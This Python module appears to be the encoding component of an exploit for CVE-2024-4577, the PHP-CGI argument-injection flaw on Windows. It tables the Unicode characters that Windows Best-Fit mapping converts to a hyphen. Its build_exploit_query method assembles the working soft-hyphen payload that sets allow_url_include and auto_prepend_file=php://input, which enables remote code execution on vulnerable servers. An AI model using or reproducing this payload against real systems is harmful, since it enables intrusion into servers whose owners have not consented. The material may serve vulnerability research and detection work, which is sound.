"""
BestFitEncoder — the heart of CVE-2024-4577.

Windows "Best-Fit" character mapping converts certain Unicode characters
to ASCII equivalents during WideCharToMultiByte conversion. The soft hyphen
(U+00AD, byte 0xAD in Windows-1252) maps to hyphen-minus (U+002D, 0x2D),
bypassing PHP's CVE-2012-1823 fix that only blocks literal 0x2D.
"""

from dataclasses import dataclass
from enum import Enum


class CodePage(Enum):
    WINDOWS_1252 = "1252"
    SHIFT_JIS = "932"
    GBK = "936"
    BIG5 = "950"


@dataclass(frozen=True)
class BestFitMapping:
    source: int
    target: int
    code_pages: tuple[CodePage, ...]
    name: str


_ALL_PAGES = (CodePage.WINDOWS_1252, CodePage.SHIFT_JIS, CodePage.GBK, CodePage.BIG5)
_CJK_PAGES = (CodePage.SHIFT_JIS, CodePage.GBK, CodePage.BIG5)

BESTFIT_HYPHEN_MAPPINGS: list[BestFitMapping] = [
    BestFitMapping(0x00AD, 0x2D, _ALL_PAGES, "SOFT HYPHEN"),
    BestFitMapping(0x2010, 0x2D, (CodePage.GBK, CodePage.BIG5), "HYPHEN"),
    BestFitMapping(0x2011, 0x2D, (CodePage.GBK, CodePage.BIG5), "NON-BREAKING HYPHEN"),
    BestFitMapping(0x2012, 0x2D, (CodePage.GBK,), "FIGURE DASH"),
    BestFitMapping(0x2013, 0x2D, (CodePage.SHIFT_JIS,), "EN DASH"),
    BestFitMapping(0xFE58, 0x2D, (CodePage.BIG5,), "SMALL EM DASH"),
    BestFitMapping(0xFF0D, 0x2D, _CJK_PAGES, "FULLWIDTH HYPHEN-MINUS"),
]

DEFAULT_BYPASS_CHAR = 0xAD


class BestFitEncoder:
    def __init__(self, bypass_char: int = DEFAULT_BYPASS_CHAR):
        self.bypass_char = bypass_char

    def encode_flag(self, flag: str) -> str:
        if flag.startswith("-"):
            flag = flag[1:]
        return f"%{self.bypass_char:02X}{flag}"

    def encode_query_string(self, flags: list[str]) -> str:
        encoded_parts = []
        for flag in flags:
            key_value = flag.lstrip("-")
            encoded = f"%{self.bypass_char:02X}{key_value}"
            encoded_parts.append(encoded)
        return "+".join(encoded_parts)

    def build_exploit_query(self) -> str:
        return self.encode_query_string([
            "-d allow_url_include=1",
            "-d auto_prepend_file=php://input",
        ])

    @staticmethod
    def get_bypass_chars(code_page: CodePage | None = None) -> list[BestFitMapping]:
        if code_page is None:
            return BESTFIT_HYPHEN_MAPPINGS
        return [m for m in BESTFIT_HYPHEN_MAPPINGS if code_page in m.code_pages]

    @staticmethod
    def demonstrate_mapping() -> str:
        lines = [
            "Windows Best-Fit Character Mapping (Hyphen-Minus Target 0x2D)",
            "=" * 65,
            "",
            f"{'Source':<12} {'Hex':<10} {'Name':<28} {'Code Pages'}",
            f"{'─' * 12} {'─' * 10} {'─' * 28} {'─' * 20}",
        ]
        for m in BESTFIT_HYPHEN_MAPPINGS:
            pages = ", ".join(cp.value for cp in m.code_pages)
            lines.append(f"U+{m.source:04X}       0x{m.source:02X}      {m.name:<28} {pages}")
        lines.extend([
            "",
            "The CVE-2024-4577 exploit uses 0xAD (SOFT HYPHEN) as the primary",
            "bypass character. PHP's CVE-2012-1823 fix only checks for 0x2D,",
            "so 0xAD passes through the filter. Windows then converts 0xAD → 0x2D",
            "via Best-Fit mapping, and PHP-CGI interprets it as a CLI flag.",
        ])
        return "\n".join(lines)
